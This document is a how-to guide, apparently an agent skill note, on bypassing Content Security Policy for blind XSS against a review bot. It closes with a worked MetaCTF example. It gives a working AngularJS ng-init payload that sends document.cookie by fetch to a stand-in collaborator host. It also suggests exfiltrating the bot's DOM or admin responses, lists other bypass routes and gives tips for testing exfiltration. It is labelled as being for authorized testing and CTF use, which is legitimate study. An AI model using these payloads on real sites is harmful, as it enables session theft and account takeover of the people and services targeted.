# CSP bypass for blind XSS against a review bot

When the target has a Content Security Policy, raw inline JS (`<script>…</script>`,
`onfocus=`, `onerror=`) is usually dead. But a CSP that whitelists a CDN which hosts
AngularJS is bypassable. Authorized testing / CTF only.

## Read the policy first

Fetch the page and look at `content-security-policy`. The two directives that decide
everything:

- **`script-src`** — where scripts may come from. Look for whitelisted CDNs
  (`cdnjs.cloudflare.com`, `*.googleapis.com`, `ajax.googleapis.com`,
  `unpkg.com`, …). Note the absence of `'unsafe-inline'` (kills inline handlers) and
  `'unsafe-eval'` (kills Angular's default `Function`-based expression compiler, JSONP
  `eval`, etc.).
- **`connect-src`** — where `fetch`/XHR/`sendBeacon`/WebSocket may go. `connect-src *`
  (or your host) means once you have JS, you can exfiltrate anywhere. Navigation
  (`location=`) is not restricted by CSP unless `navigate-to` is set, so it's a fallback
  exfil channel.

Also note `img-src` — if it's not `*`/your host, the no-JS image/CSS confirm callback
(skill step 2) won't reach you. With a strict CSP you often can't confirm the bot's
visit out-of-band at all until your real payload fires.

## The AngularJS gadget (whitelisted CDN hosts Angular)

If `script-src` whitelists a CDN that serves AngularJS, inject Angular from it plus an
Angular template. `ng-csp` makes Angular use its AST **interpreter** instead of the
`Function` constructor, so it runs even without `'unsafe-eval'`. Angular ≥1.6 removed
the expression sandbox, so expressions can reach the DOM/window through plain property
access — no code compilation, nothing the CSP blocks.

```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.8.2/angular.min.js"></script>
<div ng-app ng-csp> … Angular template … </div>
```

The comment/field must render as **raw HTML** (server-side reflection) so the
`<script src>` is in the served markup and actually executes. Scripts set via innerHTML
don't run — but a stored/reflected comment echoed into the page source does.

## Trigger: prefer FOCUS-FREE against a headless bot

The textbook payload uses `<input autofocus ng-focus="…">`. **This often fails against a
review bot**, because a plain headless browser has no focused window, so `autofocus`
never dispatches a `focus` event and `ng-focus` never runs. (It works under Puppeteer's
active page or Chrome's `Emulation.setFocusEmulationEnabled`, which is why a naive local
test can mislead you — see "testing gotchas".)

Use `ng-init` instead: it evaluates at **compile time**, no event, works on any bot. The
catch is reaching `window` without an event's `$event` and without `eval`. Route through
Angular's `FormController.$$element` (accessible since the 1.6 sandbox removal):

```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.8.2/angular.min.js"></script>
<div ng-app ng-csp>
  <form name=f></form>
  <b ng-init="f.$$element[0].ownerDocument.defaultView.fetch('https://COLLAB/c=?'+f.$$element[0].ownerDocument.cookie)"></b>
</div>
```

`<form name=f>` registers `f` on the scope; `f.$$element[0]` is the real DOM node →
`.ownerDocument` is the document → `.defaultView` is `window` → `.fetch(...)` exfils
`document.cookie`. All property access, no `Function`/`eval`, no focus. Swap `.cookie`
for `.documentElement.outerHTML` to steal the bot's DOM, or chain a second `fetch` to an
admin endpoint and exfil its response.

If you must use the focus trigger (e.g. no form gadget available), remember it needs an
active page; don't conclude the payload is broken from a plain-headless test alone.

## Other CSP-bypass angles (when no Angular on the whitelist)

- **JSONP on a whitelisted host**: `<script src="https://whitelisted/jsonp?callback=…">`
  — classic but most Google endpoints are fixed; check the specific host.
- **`'self'` + an open redirect or file-upload** that lets you host JS on-origin.
- **Reflected/stored into an existing script's source**, or a `base-uri` gap that lets
  you repoint relative script URLs.
- **Angular on `'self'`** if the app itself ships a vulnerable AngularJS.

## Testing gotchas (these cost real time — check them first)

- **`autofocus` doesn't fire in plain headless Chrome** (no focused window). Enable CDP
  `Emulation.setFocusEmulationEnabled({enabled:true})` to mimic an active page, or just
  use the focus-free `ng-init` trigger above.
- **Private Network Access**: a public HTTPS page's `fetch`/XHR to `http://127.0.0.1` or
  other loopback/private addresses is blocked by the browser ("access to the `loopback`
  address space" / CORS-PNA) regardless of CSP. Exfil to a **public** collaborator
  (webhook.site), not a localhost listener, when testing in a real browser.
- **Confirm Angular bootstrapped**: dump the DOM; a bootstrapped `ng-app` element gains
  `class="ng-scope"`. If it's there, the engine ran and the problem is your trigger or
  exfil channel, not the CSP.
- A CSP **violation** (e.g. blocked `eval`) shows up as a `report-uri` POST and a
  `Log.entryAdded` security entry in CDP — if you see neither, nothing was blocked and
  your handler simply never fired.

## Worked example: Cookie Stealing Policy (MetaCTF)

- CSP: `script-src 'self' *.googleapis.com cdnjs.cloudflare.com` (no inline/eval),
  `connect-src *`, `img-src 'self'`.
- Sink: `/comment?id=N` reflects the `comment` field as raw HTML; a logged-in moderator
  bot reviews submitted comments. Session cookie `sandstorm_session` had no `HttpOnly`.
- The autofocus version sat silent (plain-headless bot). The focus-free `ng-init` +
  `FormController.$$element` payload above stole the moderator's cookie; replaying it to
  `/admin` gave `MetaCTF{th4t_p0l1cy_w4s_n0t_3n0ugh}`.
